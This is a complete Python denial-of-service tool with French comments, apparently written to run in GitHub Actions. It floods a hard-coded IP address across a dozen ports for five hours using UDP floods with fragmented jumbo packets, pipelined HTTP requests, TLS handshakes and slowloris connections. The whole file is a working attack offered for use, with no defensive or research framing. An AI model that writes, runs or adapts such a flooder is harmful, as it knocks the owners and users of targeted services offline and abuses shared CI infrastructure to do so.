#!/usr/bin/env python3
"""
Flood agressif pour GitHub Actions - cible IP FIXE.
- UDP massif dont 1 paquet sur 4 fragmenté (8000o), HTTP pipeliné keep-alive,
  TLS complet, slowloris pour saturer la table de conntrack.
- Aucune resolution DNS. Shardé par SHARD/SHARDS.
- Sort proprement après MAX_RUNTIME.
"""

import os
import random
import socket
import ssl
import struct
import sys
import threading
import time

# ------------------------- CONFIG -------------------------
TARGET = os.environ.get("TARGET", "92.184.124.224")
SHARD = int(os.environ.get("SHARD", "0"))
SHARDS = max(1, int(os.environ.get("SHARDS", "1")))
MAX_RUNTIME = int(os.environ.get("MAX_RUNTIME", "18000"))   # 5h pile
SIZE = int(os.environ.get("SIZE", "1400"))
JUMBO = int(os.environ.get("JUMBO", "8000"))
MAX_THREADS = int(os.environ.get("MAX_THREADS", "140"))
# ----------------------------------------------------------

PORTS = [80, 443, 8080, 8443, 9000, 7547, 8000, 8888, 53, 3306, 8008, 4443]
TLS_PORTS = {443, 8443, 4443}
SLOW_PORTS = {80, 443, 8080}

PER = {"udp": 14, "tcp": 10, "tls": 6, "slow": 4}

STOP = threading.Event()
_slock = threading.Lock()
_ip = {"v": None}
_stats = {"udp": 0, "http": 0, "tls": 0, "slow": 0}

TLS_CTX = ssl._create_unverified_context()

BLOBS = [os.urandom(SIZE) for _ in range(32)]
JUMBOS = [os.urandom(JUMBO) for _ in range(8)]


def get_ip():
    return _ip["v"]


def bump(k, n=1):
    with _slock:
        _stats[k] = _stats.get(k, 0) + n


def check_target(t):
    """IP fixe -> renvoyée telle quelle. Fallback : une seule resolution si domaine."""
    try:
        socket.inet_aton(t)
        return t
    except OSError:
        pass
    for _ in range(5):
        try:
            infos = socket.getaddrinfo(t, None, socket.AF_INET, socket.SOCK_STREAM)
            ips = sorted({x[4][0] for x in infos})
            if ips:
                return random.choice(ips)
        except Exception:
            pass
        time.sleep(2)
    return None


def _req():
    return (b"GET /?%d HTTP/1.1\r\nHost: x\r\n"
            b"User-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\n"
            b"Accept: */*\r\nAccept-Encoding: gzip, deflate, br\r\n"
            b"Cache-Control: no-cache\r\nConnection: keep-alive\r\n\r\n"
            % random.getrandbits(48))


# ----------------------- VECTEURS -----------------------

def udp_worker(port):
    while not STOP.is_set():
        ip = get_ip()
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 20)
        except OSError:
            pass
        try:
            for i in range(400):
                if STOP.is_set():
                    break
                blob = JUMBOS[random.randrange(8)] if (i & 3) == 0 else BLOBS[random.randrange(32)]
                try:
                    s.sendto(blob, (ip, port))
                    bump("udp")
                except OSError:
                    pass
        finally:
            s.close()


def _tcp():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
    try:
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except OSError:
        pass
    s.settimeout(3)
    return s


def tcp_worker(port):
    while not STOP.is_set():
        ip = get_ip()
        s = _tcp()
        try:
            s.connect((ip, port))
            for _ in range(6):
                if STOP.is_set():
                    break
                try:
                    s.send(_req())
                    bump("http")
                except OSError:
                    break
            try:
                s.recv(512)
            except OSError:
                pass
        except OSError:
            pass
        finally:
            try:
                s.close()
            except OSError:
                pass


def tls_worker(port):
    while not STOP.is_set():
        ip = get_ip()
        s = None
        try:
            s = TLS_CTX.wrap_socket(socket.socket(socket.AF_INET, socket.SOCK_STREAM),
                                    server_hostname=ip)
            s.settimeout(5)
            s.connect((ip, port))
            bump("tls")
            try:
                s.send(_req())
                bump("http")
            except OSError:
                pass
            try:
                s.recv(512)
            except OSError:
                pass
        except Exception:
            pass
        finally:
            if s:
                try:
                    s.close()
                except OSError:
                    pass


def slow_worker(port):
    """Connexions tenues ouvertes avec headers incomplets."""
    while not STOP.is_set():
        ip = get_ip()
        s = _tcp()
        try:
            s.connect((ip, port))
            s.send(b"GET /?%d HTTP/1.1\r\nHost: x\r\nX-Pad: " % random.getrandbits(32))
            end = time.time() + random.uniform(6, 18)
            while time.time() < end and not STOP.is_set():
                time.sleep(1)
                try:
                    s.send(b"a")
                except OSError:
                    break
            bump("slow")
        except OSError:
            pass
        finally:
            try:
                s.close()
            except OSError:
                pass


# ------------------------- MAIN -------------------------

def main():
    ip = check_target(TARGET)
    if not ip:
        print("[x] cible injoignable/invalide : %s" % TARGET, flush=True)
        sys.exit(1)
    _ip["v"] = ip

    ports = PORTS[SHARD::SHARDS] or PORTS
    print("[*] shard %d/%d cible %s ports %s durée %ds"
          % (SHARD, SHARDS, ip, ports, MAX_RUNTIME), flush=True)

    threads = []
    for p in ports:
        for _ in range(PER["udp"]):
            threads.append(threading.Thread(target=udp_worker, args=(p,), daemon=True))
        for _ in range(PER["tcp"]):
            threads.append(threading.Thread(target=tcp_worker, args=(p,), daemon=True))
        if p in TLS_PORTS:
            for _ in range(PER["tls"]):
                threads.append(threading.Thread(target=tls_worker, args=(p,), daemon=True))
        if p in SLOW_PORTS:
            for _ in range(PER["slow"]):
                threads.append(threading.Thread(target=slow_worker, args=(p,), daemon=True))

    if len(threads) > MAX_THREADS:
        random.shuffle(threads)
        threads = threads[:MAX_THREADS]
    print("[*] %d threads" % len(threads), flush=True)

    for t in threads:
        t.start()

    start = time.time()
    last = 0
    while not STOP.is_set():
        if STOP.wait(15):
            break
        el = time.time() - start
        with _slock:
            snap = dict(_stats)
        tot = sum(snap.values())
        print("%5.0fs pps=%.0f %s"
              % (el, (tot - last) / 15.0,
                 " ".join("%s:%d" % kv for kv in snap.items())), flush=True)
        last = tot
        if el >= MAX_RUNTIME:
            print("[*] durée atteinte, sortie propre.", flush=True)
            break

    STOP.set()
    el = max(time.time() - start, 1)
    tot = sum(_stats.values())
    print("[+] fin: %d paquets en %.0fs (%.0f/s)" % (tot, el, tot / el), flush=True)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        STOP.set()
